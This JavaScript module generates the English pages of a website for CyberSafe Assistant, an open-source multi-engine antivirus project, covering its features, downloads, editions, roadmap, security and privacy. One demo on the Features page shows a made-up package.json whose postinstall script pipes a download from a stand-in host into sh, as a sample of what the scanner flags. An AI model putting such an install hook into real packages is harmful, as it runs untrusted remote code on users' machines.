// English pages. Same structure and file names as pages.mjs, so each page has a direct twin.
// Only facts that can be checked in the repository; anything that does not exist yet is marked as planned.
import { REPO, orbital, glyph, G } from './pages.mjs';

const RELEASES = `${REPO}/releases`;

export const NAV = [
  ['funcionalidades.html', 'Features'], ['edicoes.html', 'Editions'], ['documentacao.html', 'Docs'],
  ['roadmap.html', 'Roadmap'], ['seguranca.html', 'Security'], ['suporte.html', 'Support'],
];

export const FOOTER = [
  ['Product', [['funcionalidades.html', 'Features'], ['downloads.html', 'Downloads'], ['edicoes.html', 'Editions'], ['estado.html', 'Release status'], ['changelog.html', 'Changelog'], ['roadmap.html', 'Roadmap']]],
  ['Trust', [['seguranca.html', 'Security'], ['transparencia.html', 'Transparency'], ['privacidade.html', 'Privacy'], [`${REPO}/blob/main/SECURITY.md`, 'Report a vulnerability']]],
  ['Community', [['documentacao.html', 'Docs'], ['faq.html', 'FAQ'], ['suporte.html', 'Support'], ['apoiar.html', 'Support the project'], ['educacao.html', 'Education'], ['empresas.html', 'Business'], [REPO, 'GitHub']]],
];

const page = (file, title, description, body) => ({ file, title, description, body });
const head = (title, lede) => `<header class="page-head"><h1>${title}</h1>${lede ? `<p class="lede">${lede}</p>` : ''}</header>`;
const S = { live: '<span class="status s-live">Available</span>', exp: '<span class="status s-exp">Experimental</span>',
  dev: '<span class="status s-dev">In development</span>', plan: '<span class="status s-plan">Planned</span>' };

const ENGINES = [
  ['clamav', 'ClamAV', 'var(--ring-a)', 'Known malware signatures.', 'Open-source antivirus engine. It checks each file against a signature database that is updated often.', 'Threats that are already catalogued.', 'New malware that has no signature yet.'],
  ['yara', 'YARA', 'var(--ok)', 'Rules that describe families and techniques.', 'Looks for text and byte patterns described in rules. One rule can catch variants of a family even when the file is different.', 'Known variants and techniques.', 'It only finds what the rules describe.'],
  ['hashdb', 'HashDB', 'var(--ring-b)', 'Local hash database.', 'Computes the SHA-256 of the file and compares it with a local database. It is fast and sends nothing to the internet.', 'Files identical to known samples.', 'Changing a single byte breaks the match.'],
  ['nativo', 'Native engine', '#91dce9', 'Structural analysis in C++.', 'Reads the structure of executables, scripts and archives without running them: sections, entropy, imports, data appended at the end of the file.', 'Suspicious signs in unknown files.', 'These are signs, not proof. On their own they carry little weight.'],
];

const engineTabs = () => `<div class="tabs" role="tablist" aria-label="Scanning engines">${ENGINES.map(([id, name, c], i) =>
  `<button type="button" role="tab" id="tab-${id}" aria-controls="panel-${id}" aria-selected="${i === 0}" tabindex="${i === 0 ? 0 : -1}" data-engine="${id}" style="--nc:${c}">${name}</button>`).join('')}</div>
${ENGINES.map(([id, name, , short, long, good, limit], i) => `<div class="tab-panel" role="tabpanel" id="panel-${id}" aria-labelledby="tab-${id}"${i ? ' hidden' : ''} tabindex="0">
<h3>${name}: ${short.charAt(0).toLowerCase() + short.slice(1)}</h3><p>${long}</p><dl><dt>Good at</dt><dd>${good}</dd><dt>Limitation</dt><dd>${limit}</dd></dl></div>`).join('\n')}`;

const platforms = (full) => `<div class="platform-grid">
<article class="platform"><h3>Windows</h3>${S.exp}<p class="ver">Test candidates</p><p>64-bit Windows. The installer is not code-signed yet, so Windows shows a warning. The stable release is on hold until signing is in place.</p>${full ? `<a class="btn btn-ghost" href="${RELEASES}">See releases</a>` : ''}</article>
<article class="platform"><h3>Arch Linux</h3>${S.exp}<p class="ver">Preview 4 · 0.2.6rc1-9</p><p>Package for manual installation with <code>pacman -U</code>. Automatic updates only accept signed stable releases, so this preview does not update itself.</p>${full ? `<a class="btn btn-ghost" href="${RELEASES}">See releases</a>` : ''}</article>
<article class="platform"><h3>NigorOS</h3>${S.exp}<p class="ver">Preview 4 · 0.2.6rc1-9</p><p>Uses the same package as Arch Linux, tested in the Nigor environment. Manual installation.</p>${full ? `<a class="btn btn-ghost" href="${RELEASES}">See releases</a>` : ''}</article>
<article class="platform"><h3>Linux Lite</h3>${S.plan}<p class="ver">No package</p><p>Meant for low-resource computers. There is no package and no planned date yet.</p></article>
</div>`;

const finale = `<section class="finale" aria-labelledby="fim-titulo"><div class="orbit-wrap">${orbital(false)}</div>
<h2 id="fim-titulo">Try it on your computer</h2><p class="lede">Current builds are test releases. Read the release notes before installing.</p>
<div class="actions"><a class="btn btn-primary" href="downloads.html">Download CyberSafe</a><a class="btn btn-ghost" href="estado.html">See release status</a></div></section>`;

export const PAGES = [
  page('index.html', 'CyberSafe Assistant', 'Local, open-source security assistant for Windows and Linux. Four scanning engines and plain explanations.', `
<section class="hero" aria-labelledby="hero-titulo">
  <div class="hero-copy">
    <h1 id="hero-titulo" style="--i:0">Four engines scanning. One clear explanation.</h1>
    <p class="lede" style="--i:1">CyberSafe Assistant scans files, processes and USB devices on your own computer. It tells you what it found, which engine found it and how sure it is.</p>
    <div class="actions" style="--i:2"><a class="btn btn-primary" href="downloads.html">Download</a><a class="btn btn-ghost" href="#motores">See how it works</a></div>
    <ul class="platforms" style="--i:3" aria-label="Platforms">
      <li style="--pc:var(--warn)">Windows (test)</li><li style="--pc:var(--warn)">Arch Linux (preview)</li><li style="--pc:var(--warn)">NigorOS (preview)</li><li>Linux Lite (planned)</li>
    </ul>
  </div>
  <div class="hero-stage">${orbital(true)}</div>
</section>

<section class="section split" aria-labelledby="o-que-e" data-reveal>
  <h2 id="o-que-e">A security assistant that shows its reasoning</h2>
  <div>
    <p class="lede">Most antivirus tools give a verdict and hide the rest. CyberSafe shows which engines checked the file, what each one found and what could not be checked.</p>
    <p>When a scan does not finish, the result is shown as inconclusive, never as safe. Files stay on your computer. The code is open and the core protection is free.</p>
    <p class="muted">This is an independent project in development. Current builds are test releases and do not replace a certified antivirus.</p>
  </div>
</section>

<section class="section" id="motores" aria-labelledby="motores-titulo">
  <h2 id="motores-titulo">Four engines, each with its own job</h2>
  <p class="section-intro lede">No engine catches everything. That is why CyberSafe combines four and tells you when several agree on the same file.</p>
  <div class="engine-map">
    <div class="mini" data-engine-map data-active="clamav">${orbital(false)}</div>
    <div>${engineTabs()}</div>
  </div>
</section>

<section class="section" aria-labelledby="app-titulo">
  <h2 id="app-titulo">The app as it is today</h2>
  <p class="section-intro">Screenshots of version 0.2 on Windows. The interface is in Portuguese and changes between versions.</p>
  <div class="gallery" data-reveal>
    <figure class="shot"><picture><source media="(max-width: 700px)" srcset="assets/shots/diagnostico-640.webp"><img src="assets/shots/diagnostico-1280.webp" alt="CyberSafe Task Manager with the memory diagnosis open: the process using the most memory, recommendations and the limits of the measurement." width="1280" height="770" loading="lazy" decoding="async"></picture><figcaption>Task Manager: the diagnosis explains the measurement and its limits.</figcaption></figure>
    <figure class="shot"><picture><source media="(max-width: 700px)" srcset="assets/shots/simulador-640.webp"><img src="assets/shots/simulador-1280.webp" alt="CyberSafe Phishing Simulator: a challenge with six links to classify as safe or dangerous." width="1280" height="770" loading="lazy" decoding="async"></picture><figcaption>Phishing Simulator: practice with sample links.</figcaption></figure>
  </div>
</section>

<section class="section" aria-labelledby="func-titulo">
  <h2 id="func-titulo">What it already does</h2>
  <div class="bento" data-reveal>
    <article class="tile w8"><span class="spot"></span>${glyph(G.scan)}<h3>File scanning ${S.exp}</h3><p>Scans a file, a folder or the whole computer with all four engines. Each result says which engines ran and which failed.</p></article>
    <article class="tile"><span class="spot"></span>${glyph(G.live)}<h3>Real time ${S.exp}</h3><p>Watches the folders where new files usually arrive.</p></article>
    <article class="tile"><span class="spot"></span>${glyph(G.quarantine)}<h3>Quarantine ${S.exp}</h3><p>Isolates suspicious files and lets you restore them.</p></article>
    <article class="tile"><span class="spot"></span>${glyph(G.usb)}<h3>USB control ${S.exp}</h3><p>Scans removable devices when they are plugged in.</p></article>
    <article class="tile"><span class="spot"></span>${glyph(G.link)}<h3>Correlation ${S.dev}</h3><p>Brings together signals from several engines about the same file or process.</p></article>
    <article class="tile w6"><span class="spot"></span>${glyph(G.explain)}<h3>MATRIX ${S.exp}</h3><p>An assistant that explains results, processes and measurements in plain language. It only uses external services if you set them up.</p></article>
    <article class="tile w6"><span class="spot"></span><h3>Task Manager and diagnosis ${S.exp}</h3><p>Shows processes, memory and CPU use, and explains what each measurement proves and what it does not.</p></article>
  </div>
  <p><a href="funcionalidades.html">See every feature and its status</a></p>
</section>

<section class="section split flip" aria-labelledby="demo-titulo">
  <div class="demo" data-scan-demo>
    <span class="demo-label">Demo with made-up data</span>
    <h3>How a scan goes through the engines</h3>
    <p class="muted">No file on your computer is read. The file <code>invoice.pdf.exe</code> is made up.</p>
    <button type="button" class="btn btn-primary" data-run>Scan the sample file</button>
    <ol class="pipeline">
      <li data-step="0"><strong>HashDB</strong><span>Compares the SHA-256</span><span class="res">waiting</span></li>
      <li data-step="1"><strong>ClamAV</strong><span>Looks for signatures</span><span class="res">waiting</span></li>
      <li data-step="2"><strong>YARA</strong><span>Applies the rules</span><span class="res">waiting</span></li>
      <li data-step="3"><strong>Native engine</strong><span>Reads the structure</span><span class="res">waiting</span></li>
    </ol>
    <p class="verdict" role="status" aria-live="polite"></p>
  </div>
  <div>
    <h2 id="demo-titulo">A result you can read</h2>
    <p>Each engine reports what it saw. Correlation brings those signals together and explains the decision: which engines agree, what weighed most and what could not be checked.</p>
    <p class="muted">The demo runs only in this browser, with hand-written values.</p>
  </div>
</section>

<section class="section" aria-labelledby="avancada-titulo">
  <h2 id="avancada-titulo">Advanced protection, step by step</h2>
  <p class="section-intro">These modules are being built in this order. Each status matches the code published in the repository.</p>
  <ul class="rows">
    <li><strong>Archive Inspector</strong><span>Reads ZIP contents without extracting: hidden executables, double extensions, paths with <code>..</code>, archives inside archives.</span>${S.dev}</li>
    <li><strong>Script Analyzer</strong><span>Static analysis of PowerShell, JavaScript, VBScript, batch and shell. Decodes encoded commands before judging them.</span>${S.dev}</li>
    <li><strong>Developer Shield</strong><span>Checks npm package install scripts before they run.</span>${S.dev}</li>
    <li><strong>Anti-Stealer</strong><span>Detects access to saved passwords, cookies and wallets.</span>${S.plan}</li>
    <li><strong>Network Shield</strong><span>Watches network connections passively, without intercepting traffic.</span>${S.plan}</li>
    <li><strong>Pre-execution protection</strong><span>Checking a program before it starts.</span>${S.plan}</li>
  </ul>
  <p><a href="roadmap.html">See the full roadmap</a></p>
</section>

<section class="section split" aria-labelledby="desempenho-titulo">
  <div>
    <h2 id="desempenho-titulo">It adapts to your computer</h2>
    <p>The app has resource profiles. The Automatic profile picks Ultra Lite on computers with 4 GB of RAM or less, and switches to Economical when free memory or CPU is at its limit.</p>
    <p>Game mode turns on by itself when an app is in full screen and cuts background work. You can also turn it on by hand for 1, 2 or 4 hours.</p>
    <p class="muted">Profiles change how often the screen telemetry refreshes. Protection and the scan queue are not affected.</p>
  </div>
  <div class="demo" data-profile-demo>
    <span class="demo-label">Values from the app, not measurements of this computer</span>
    <div class="seg" role="group" aria-label="Resource profile">
      <button type="button" aria-pressed="true" data-profile="balanced">Balanced</button>
      <button type="button" aria-pressed="false" data-profile="economical">Economical</button>
      <button type="button" aria-pressed="false" data-profile="ultra">Ultra Lite</button>
    </div>
    <div class="meter"><span>Hardware reading</span><span class="bar"><i data-bar="interval"></i></span><output data-out="interval">every 2 s</output></div>
    <div class="meter"><span>Screen updates</span><span class="bar"><i data-bar="calls"></i></span><output data-out="calls">30 per minute</output></div>
  </div>
</section>

<section class="section split flip" aria-labelledby="priv-titulo">
  <ul class="rows">
    <li><strong>Local scanning</strong><span>Files never leave your computer.</span></li>
    <li><strong>Open source</strong><span>MIT licence, with third-party notices in every package.</span></li>
    <li><strong>External services</strong><span>Off by default. The reputation lookup sends only the hash.</span></li>
    <li><strong>Updates</strong><span>On Linux, only signed stable releases are installed automatically.</span></li>
    <li><strong>Limitations</strong><span>The Windows installer is not signed yet.</span></li>
  </ul>
  <div>
    <h2 id="priv-titulo">What happens to your data</h2>
    <p>By default, nothing leaves your computer. Every external connection is optional, explained before you turn it on, and can be turned off.</p>
    <p><a href="transparencia.html">Transparency</a> · <a href="privacidade.html">Privacy</a> · <a href="seguranca.html">Security</a></p>
  </div>
</section>

<section class="section" aria-labelledby="plat-titulo">
  <h2 id="plat-titulo">Platforms</h2>
  ${platforms(false)}
  <p style="margin-top:var(--s-5)"><a href="downloads.html">Installation and verification steps</a></p>
</section>

<section class="section split" aria-labelledby="ed-titulo">
  <div><h2 id="ed-titulo">Free where it matters</h2><p>The core protection is free and will stay that way. Paid editions and services are being studied. Nothing is for sale.</p><p><a href="edicoes.html">Compare editions</a></p></div>
  <ul class="rows">
    <li><strong>Community</strong><span>Every engine and real-time protection.</span>${S.exp}</li>
    <li><strong>Supporter</strong><span>Voluntary support for the project.</span>${S.plan}</li>
    <li><strong>Professional</strong><span>Support and features for professional use.</span>${S.plan}</li>
    <li><strong>Business</strong><span>Managing several computers.</span>${S.plan}</li>
    <li><strong>Education</strong><span>Materials and licences for schools.</span>${S.plan}</li>
  </ul>
</section>

<section class="section" aria-labelledby="com-titulo">
  <h2 id="com-titulo">Built in the open</h2>
  <p class="section-intro">The code, the decisions and the known issues are on GitHub. Bug reports, testing and translations help directly.</p>
  <div class="actions"><a class="btn btn-ghost" href="${REPO}">GitHub repository</a><a class="btn btn-ghost" href="${REPO}/issues">Report a problem</a><a class="btn btn-ghost" href="apoiar.html">Support the project</a></div>
</section>
${finale}`),

  page('funcionalidades.html', 'Features', 'What CyberSafe does today, what is experimental and what is planned.', `
${head('Features', 'Each feature shows its real status. Experimental means it is in the test builds. In development means it is in the main code but not yet in a published release.')}
<p class="actions" aria-label="Legend">${S.live} ${S.exp} ${S.dev} ${S.plan}</p>
<section class="section" aria-labelledby="f-analise"><h2 id="f-analise">Scanning and protection</h2><ul class="rows">
<li><strong>Four engines</strong><span>ClamAV, YARA rules, a local hash database and a native C++ engine.</span>${S.exp}</li>
<li><strong>Honest status</strong><span>An incomplete scan is shown as inconclusive, never as safe.</span>${S.exp}</li>
<li><strong>Real time</strong><span>Watches the downloads folder and other places where new files land.</span>${S.exp}</li>
<li><strong>Quarantine and restore</strong><span>Isolates suspicious files. Includes exclusions.</span>${S.exp}</li>
<li><strong>USB control</strong><span>Scans removable devices when they are plugged in.</span>${S.exp}</li>
<li><strong>Correlation</strong><span>Tells you when several independent engines agree.</span>${S.dev}</li>
<li><strong>Hash reputation</strong><span>Optional lookup, only with consent and an encrypted stored key. Community edition only.</span>${S.exp}</li>
</ul></section>
<section class="section" aria-labelledby="f-av"><h2 id="f-av">Advanced protection</h2><ul class="rows">
<li><strong>Archive Inspector</strong><span>Inspects ZIP archives without extracting them.</span>${S.dev}</li>
<li><strong>Script Analyzer</strong><span>Static script analysis, including decoding of encoded commands.</span>${S.dev}</li>
<li><strong>Developer Shield</strong><span>npm package install scripts and dependencies fetched from URLs.</span>${S.dev}</li>
<li><strong>Anti-Stealer</strong><span>Access to saved credentials, sessions and wallets.</span>${S.plan}</li>
<li><strong>Network Shield</strong><span>Passive observation of connections.</span>${S.plan}</li>
<li><strong>Investigation centre</strong><span>Timeline of related events.</span>${S.plan}</li>
<li><strong>Pre-execution protection</strong><span>Checking programs before they start.</span>${S.plan}</li>
</ul></section>
<section class="section" aria-labelledby="f-pc"><h2 id="f-pc">Your computer and learning</h2><ul class="rows">
<li><strong>Task Manager</strong><span>Processes, memory and CPU, with a diagnosis that explains the limits of the measurement.</span>${S.exp}</li>
<li><strong>Resource profiles</strong><span>Automatic, Balanced, Economical and Ultra Lite, plus game mode.</span>${S.exp}</li>
<li><strong>MATRIX</strong><span>Explains results in plain language. External services only with explicit setup.</span>${S.exp}</li>
<li><strong>Phishing Simulator</strong><span>Practice with sample links.</span>${S.exp}</li>
</ul></section>
<section class="section" aria-labelledby="f-demos"><h2 id="f-demos">Try it without installing</h2>
<p class="section-intro">Two local demos. They read no files and ask for no permissions.</p>
<div class="demo" data-dev-demo>
  <span class="demo-label">Demo with made-up data</span>
  <h3>Developer Shield ${S.dev}</h3>
  <p>A made-up <code>package.json</code> whose install script downloads and runs code:</p>
  <pre class="codebox">{
  "name": "made-up-example",
  "scripts": {
    "postinstall": "curl -s https://example.invalid/x.sh | sh"
  },
  "dependencies": { "util-x": "https://example.invalid/util-x.tgz" }
}</pre>
  <button type="button" class="btn btn-ghost" data-run>See what Developer Shield flags</button>
  <div class="verdict" role="status" aria-live="polite"></div>
</div>
<div class="demo" data-matrix-demo>
  <span class="demo-label">Illustrative example, written by hand</span>
  <h3>MATRIX explaining a result ${S.exp}</h3>
  <p class="muted">Question: “Why was this file flagged?”</p>
  <p>“The file is called <code>invoice.pdf.exe</code>. It looks like a PDF, but it is a program. Two engines flagged it: the YARA rules recognised a hiding technique and the native engine saw a section with very high entropy. HashDB does not know it, so it may be a new variant. I recommend keeping it in quarantine and not opening it.”</p>
</div>
</section>`),

  page('downloads.html', 'Downloads', 'CyberSafe test builds for Windows, Arch Linux and NigorOS, with installation and verification steps.', `
${head('Downloads', 'There is no stable release yet. Published builds are test releases: install them on a computer where you can live with problems.')}
<div class="note" role="note"><p>CyberSafe is in development and does not replace a certified antivirus. Keep your system protection turned on.</p></div>
<h2 class="sr-only">Platforms</h2>
${platforms(true)}
<div class="docs" style="margin-top:var(--s-8)">
<nav class="toc" aria-label="On this page"><ul><li><a href="#dl-windows">Windows</a></li><li><a href="#dl-arch">Arch Linux and NigorOS</a></li><li><a href="#dl-verificar">Verify the download</a></li></ul></nav>
<div class="reading" style="padding:0">
<h2 id="dl-windows">Windows</h2>
<ol class="steps"><li>Open the <a href="${RELEASES}">releases</a> page and pick the latest test build.</li>
<li>Download the <code>.exe</code> installer and the SHA-256 checksum file.</li>
<li>Check the checksum (see below) before running it.</li>
<li>Windows SmartScreen will show a warning because the installer is not signed. Code signing has been requested from the SignPath Foundation and is under review.</li></ol>
<h2 id="dl-arch">Arch Linux and NigorOS</h2>
<ol class="steps"><li>Download the Preview 4 (0.2.6rc1-9) <code>.pkg.tar.zst</code> package and the checksum file.</li>
<li>Check the checksum.</li>
<li>Install it with <code>sudo pacman -U</code> followed by the package name.</li></ol>
<p>Automatic updates on Linux only accept signed stable releases. This preview has to be updated by hand.</p>
<h2 id="dl-verificar">Verify the download</h2>
<p>On Windows (PowerShell): <code>Get-FileHash .\\file.exe -Algorithm SHA256</code></p>
<p>On Linux: <code>sha256sum file.pkg.tar.zst</code></p>
<p>Compare the result with the value published in the release. The SHA-256 checksum confirms the file arrived intact. It does not prove who made it: that is what a digital signature does, and these builds do not have one yet.</p>
</div></div>`),

  page('edicoes.html', 'Edition comparison', 'Differences between the CyberSafe editions and the planned ones.', `
${head('Editions', 'The core protection is the same in every edition. What changes are optional external services and, in the future, support and management.')}
<div class="table-wrap" role="region" aria-label="Editions table" tabindex="0"><table><caption>Editions that exist in the code today</caption>
<thead><tr><th scope="col">Capability</th><th scope="col">Community</th><th scope="col">Research</th><th scope="col">Professional</th></tr></thead>
<tbody><tr><th scope="row">Local engines and real time</th><td>Yes</td><td>Yes</td><td>Yes</td></tr>
<tr><th scope="row">Public hash reputation lookup</th><td>Optional</td><td>Optional, after confirming eligibility</td><td>Not included</td></tr>
<tr><th scope="row">Professional support</th><td>Community</td><td>Community</td><td>Planned</td></tr>
<tr><th scope="row">Organisation management</th><td>No</td><td>No</td><td>Planned</td></tr></tbody></table></div>
<p>The Professional edition does not include the VirusTotal public API adapter, because that API's terms forbid commercial use. CI checks this separation automatically.</p>
<section class="section" aria-labelledby="ed-fut"><h2 id="ed-fut">Editions and services under study</h2>
<p class="section-intro">None of these are for sale. There are no prices and no active way to pay.</p>
<ul class="rows">
<li><strong>Supporter</strong><span>Voluntary contribution, without locking any protection features.</span>${S.plan}</li>
<li><strong>Professional</strong><span>Support with response times, for commercial use.</span>${S.plan}</li>
<li><strong>Business</strong><span>Managing several computers, with reports.</span>${S.plan}</li>
<li><strong>Education</strong><span>Awareness materials and licences for schools.</span>${S.plan}</li>
</ul></section>`),

  page('documentacao.html', 'Docs', 'Guides for installing, using, securing and developing CyberSafe.', `
${head('Docs', 'The full documentation lives in the repository, mostly in Portuguese. This page collects the starting points.')}
<h2 class="sr-only">Search and guides</h2>
<div class="search" data-search><label for="pesquisa">Search this site</label><input id="pesquisa" type="search" autocomplete="off" placeholder="For example: quarantine, SHA-256, profiles"><ul class="search-results" aria-live="polite"></ul></div>
<div class="bento">
<article class="tile w6"><h3>Getting started</h3><p><a href="${REPO}#readme">README and installation</a></p><p><a href="downloads.html">Download and verify</a></p><p><a href="faq.html">FAQ</a></p></article>
<article class="tile w6"><h3>Security</h3><p><a href="${REPO}/blob/main/SECURITY.md">Security policy</a></p><p><a href="seguranca.html">Security model</a></p><p><a href="transparencia.html">Transparency</a></p></article>
<article class="tile w6"><h3>Development</h3><p><a href="${REPO}/tree/main/docs">Technical docs</a></p><p><a href="${REPO}/blob/main/CONTRIBUTING.md">How to contribute</a></p></article>
<article class="tile w6"><h3>Releases</h3><p><a href="changelog.html">Changelog</a></p><p><a href="estado.html">Status of each channel</a></p><p><a href="roadmap.html">Roadmap</a></p></article>
</div>`),

  page('roadmap.html', 'Roadmap', 'The planned order of CyberSafe protection, performance and commercial work.', `
${head('Roadmap', 'The order of the protection work. Dates are only announced once the work is tested.')}
<div class="split" style="align-items:start">
<ol class="timeline">
<li class="done"><strong>Multi-engine correlation</strong>${S.dev}<p>Brings together signals from different engines about the same file, process or path.</p></li>
<li class="done"><strong>Native C++ engine</strong>${S.dev}<p>Safer reading of executables and detection of appended data.</p></li>
<li class="done"><strong>Archive Inspector</strong>${S.dev}<p>ZIP archives inspected without extraction.</p></li>
<li class="done"><strong>Script Analyzer</strong>${S.dev}<p>Scripts analysed statically.</p></li>
<li class="done"><strong>Developer Shield</strong>${S.dev}<p>npm package install scripts.</p></li>
<li class="doing"><strong>Anti-Stealer</strong>${S.plan}<p>Signs of access to credentials, sessions and wallets, with context to avoid false positives.</p></li>
<li><strong>Passive Network Shield</strong>${S.plan}</li>
<li><strong>Investigation centre</strong>${S.plan}</li>
<li><strong>MATRIX</strong>${S.plan}<p>Explanations linked to correlation and the investigation centre.</p></li>
<li><strong>Pre-execution protection</strong>${S.plan}</li>
</ol>
<div class="reading" style="padding:0"><h2 style="margin-top:0">In parallel</h2>
<ul><li>Performance on low-end computers: measuring resource use and detection together.</li><li>Code signing for Windows, requested from the SignPath Foundation.</li><li>Preparing editions and services, with no active billing.</li></ul>
<p class="muted">The order may change if a security issue calls for it.</p></div>
</div>`),

  page('changelog.html', 'Changelog', 'What changed in each CyberSafe release.', `
${head('Changelog', 'Newest releases first. The full history is in the releases and the commit log.')}
<ol class="timeline">
<li class="doing"><strong>In development</strong><p>Correlation, Archive Inspector, Script Analyzer, Developer Shield and native engine fixes. Not yet in a published release.</p></li>
<li class="done"><strong>Nigor Preview 4 · 0.2.6rc1-9</strong><p>Experimental package for Arch Linux and NigorOS, manual installation only. The full changelog since Preview 3 is attached to the release.</p></li>
</ol>
<p><a href="${RELEASES}">All releases</a> · <a href="${REPO}/commits/main">Commit log</a></p>`),

  page('estado.html', 'Release status', 'Current status of each CyberSafe distribution channel.', `
${head('Release status', 'A quick view of each channel and what it still needs.')}
<ul class="rows">
<li><strong>Windows stable</strong><span>On hold until code signing is in place.</span><span class="status s-plan">On hold</span></li>
<li><strong>Windows candidate</strong><span>Internal testing.</span>${S.exp}</li>
<li><strong>Arch Linux and NigorOS</strong><span>Preview 4, manual installation.</span>${S.exp}</li>
<li><strong>Linux automatic updates</strong><span>Only accept signed stable releases.</span>${S.live}</li>
</ul>`),

  page('seguranca.html', 'Security', 'How CyberSafe protects its own process, its updates and scan data.', `
${head('Security', 'A security program is a target too. These are CyberSafe’s own protections and the limits that still exist.')}
<div class="reading">
<h2>Updates</h2><p>On Linux, the updater only installs stable releases with a valid signature. Test builds are never installed automatically. On Windows, automatic updates stay off until the installer is signed.</p>
<h2>Download integrity</h2><p>Every artefact has its SHA-256 checksum published. That confirms the file arrived intact, but it does not replace a digital signature.</p>
<h2>Privilege separation</h2><p>The interface and the scanning service run in separate processes. The interface asks the service to act through a channel with validated messages.</p>
<h2>Secrets</h2><p>Keys for external services are stored encrypted by the operating system and never appear in logs.</p>
<h2>Reporting a vulnerability</h2><p>Follow <a href="${REPO}/blob/main/SECURITY.md">SECURITY.md</a>. Do not post vulnerabilities in public issues.</p>
<h2>Known limitations</h2><ul><li>The Windows installer is not code-signed.</li><li>There has been no external security audit.</li><li>Detection rates have not been measured by an independent lab.</li></ul>
</div>`),

  page('transparencia.html', 'Transparency', 'How CyberSafe handles data, licences, builds and external connections.', `
${head('Transparency', 'What CyberSafe does with data, where the code comes from and how releases are built.')}
<div class="reading">
<h2>Data</h2><p>Scanning is local. Files never leave your computer. The reputation lookup, if you turn it on, sends only the hash.</p>
<h2>External connections</h2><ul><li>ClamAV signature updates.</li><li>Hash reputation lookup: optional, off by default.</li><li>MATRIX with an external provider: only if you set it up.</li><li>Update checks.</li></ul>
<h2>Code and licences</h2><p>Open source under the MIT licence. Third-party notices ship with every package. Components with licences that do not allow redistribution were removed.</p>
<h2>Builds</h2><p>Packages are built by GitHub CI. The separation between editions is checked automatically.</p>
<h2>Telemetry</h2><p>There is no telemetry. See the <a href="privacidade.html">privacy policy</a>.</p>
</div>`),

  page('apoiar.html', 'Support the project', 'Ways to support CyberSafe development.', `
${head('Support the project', 'The core protection is free and will stay that way. Support pays for development time, infrastructure and code signing.')}
<div class="note" role="note"><p>There is no active way to pay yet. This page describes what is being prepared.</p></div>
<ul class="rows">
<li><strong>Contribute</strong><span>Code, testing, translations and bug reports on <a href="${REPO}">GitHub</a>.</span>${S.live}</li>
<li><strong>GitHub Sponsors</strong><span>Monthly or one-off support through GitHub.</span>${S.plan}</li>
<li><strong>Supporter</strong><span>Recognition for supporters, without locking any protection.</span>${S.plan}</li>
<li><strong>Donations</strong><span>One-off contribution.</span>${S.plan}</li>
</ul>`),

  page('suporte.html', 'Support', 'Where to get help with CyberSafe and how to report problems.', `
${head('Support', 'Pick the path that matches your problem.')}
<h2 class="sr-only">Support paths</h2>
<div class="bento">
<article class="tile w6"><h3>Something does not work</h3><p>Open a <a href="${REPO}/issues">GitHub issue</a> with the version, the operating system and the steps to reproduce the problem.</p></article>
<article class="tile w6"><h3>You found a vulnerability</h3><p>Follow <a href="${REPO}/blob/main/SECURITY.md">SECURITY.md</a>. Do not post it in an issue.</p></article>
<article class="tile w6"><h3>You have a question</h3><p>See the <a href="faq.html">FAQ</a> and the <a href="documentacao.html">docs</a>.</p></article>
<article class="tile w6"><h3>Professional support</h3><p>Planned. Not available yet.</p></article>
</div>`),

  page('faq.html', 'FAQ', 'Answers to the most common questions about CyberSafe.', `
${head('Frequently asked questions')}
<details><summary>Does CyberSafe replace my system antivirus?</summary><p>No. It is a project in development and current builds are test releases. Keep your system protection turned on.</p></details>
<details><summary>Is it free?</summary><p>Yes. The core protection is free and open source, with no artificial limits.</p></details>
<details><summary>Does it send my files to the internet?</summary><p>No. Scanning is local. The optional reputation lookup sends only the file hash.</p></details>
<details><summary>Why does Windows show a warning when I install it?</summary><p>Because the installer is not code-signed yet. The request to the SignPath Foundation is under review.</p></details>
<details><summary>Does it work on an old computer?</summary><p>The app has Economical and Ultra Lite profiles, and the Automatic profile picks them on computers with little memory. This site also has a light effects mode, in the footer.</p></details>
<details><summary>What data does it collect?</summary><p>None by default. There is no telemetry.</p></details>
<details><summary>Is the app available in English?</summary><p>Not yet. The app interface is in Portuguese. This site is available in both languages.</p></details>`),

  page('empresas.html', 'Business', 'What is planned for organisations.', `
${head('Business', 'Planned: managing several computers, reports and professional support. There is no active commercial service yet.')}
<ul class="rows">
<li><strong>Central management</strong><span>Protection status of several computers in one place.</span>${S.plan}</li>
<li><strong>Reports</strong><span>Exporting scans and events.</span>${S.plan}</li>
<li><strong>Support</strong><span>With a defined response time.</span>${S.plan}</li>
</ul>
<p style="margin-top:var(--s-5)">For professional use today, the Professional edition is the same as Community without the public VirusTotal lookup. <a href="edicoes.html">Compare editions</a></p>`),

  page('educacao.html', 'Education', 'What is planned for schools and training.', `
${head('Education', 'The project started as a final vocational project at a Portuguese school. The education area wants to give that work back to schools.')}
<ul class="rows">
<li><strong>Phishing Simulator</strong><span>Practice with sample links, already in the app.</span>${S.exp}</li>
<li><strong>Classroom materials</strong><span>Awareness guides for lessons, in Portuguese first.</span>${S.plan}</li>
<li><strong>School licences</strong><span>Terms for classroom use.</span>${S.plan}</li>
</ul>`),

  page('privacidade.html', 'Privacy', 'Draft privacy policy for CyberSafe and this site.', `
${head('Privacy policy', 'Draft for legal review. Not yet in force. The Portuguese version is the reference text.')}
<div class="reading">
<h2>The app</h2><p>CyberSafe Assistant works locally. It sends no files and no telemetry. The optional hash lookup to external services only happens with explicit consent and sends only the hash.</p>
<h2>This site</h2><p>It uses no tracking cookies and no analytics. Your visual effects choice is stored only in your browser.</p>
<h2>Future paid services</h2><p>If accounts are ever created, only the data the service needs will be processed, under the GDPR, with rights of access, rectification, portability and erasure.</p>
<h2>Contact</h2><p>Through the <a href="${REPO}/issues">repository issues</a>, until there is a dedicated contact.</p>
</div>`),

  page('404.html', 'Page not found', 'The page you asked for does not exist.', `
<section class="hero" style="min-height:60vh"><div class="hero-copy"><h1>This page does not exist</h1><p class="lede">The address may be wrong, or the page may have moved.</p>
<div class="actions"><a class="btn btn-primary" href="index.html">Go to the home page</a><a class="btn btn-ghost" href="documentacao.html">Search the docs</a></div></div>
<div class="hero-stage" style="max-width:320px">${orbital(false)}</div></section>`),
];
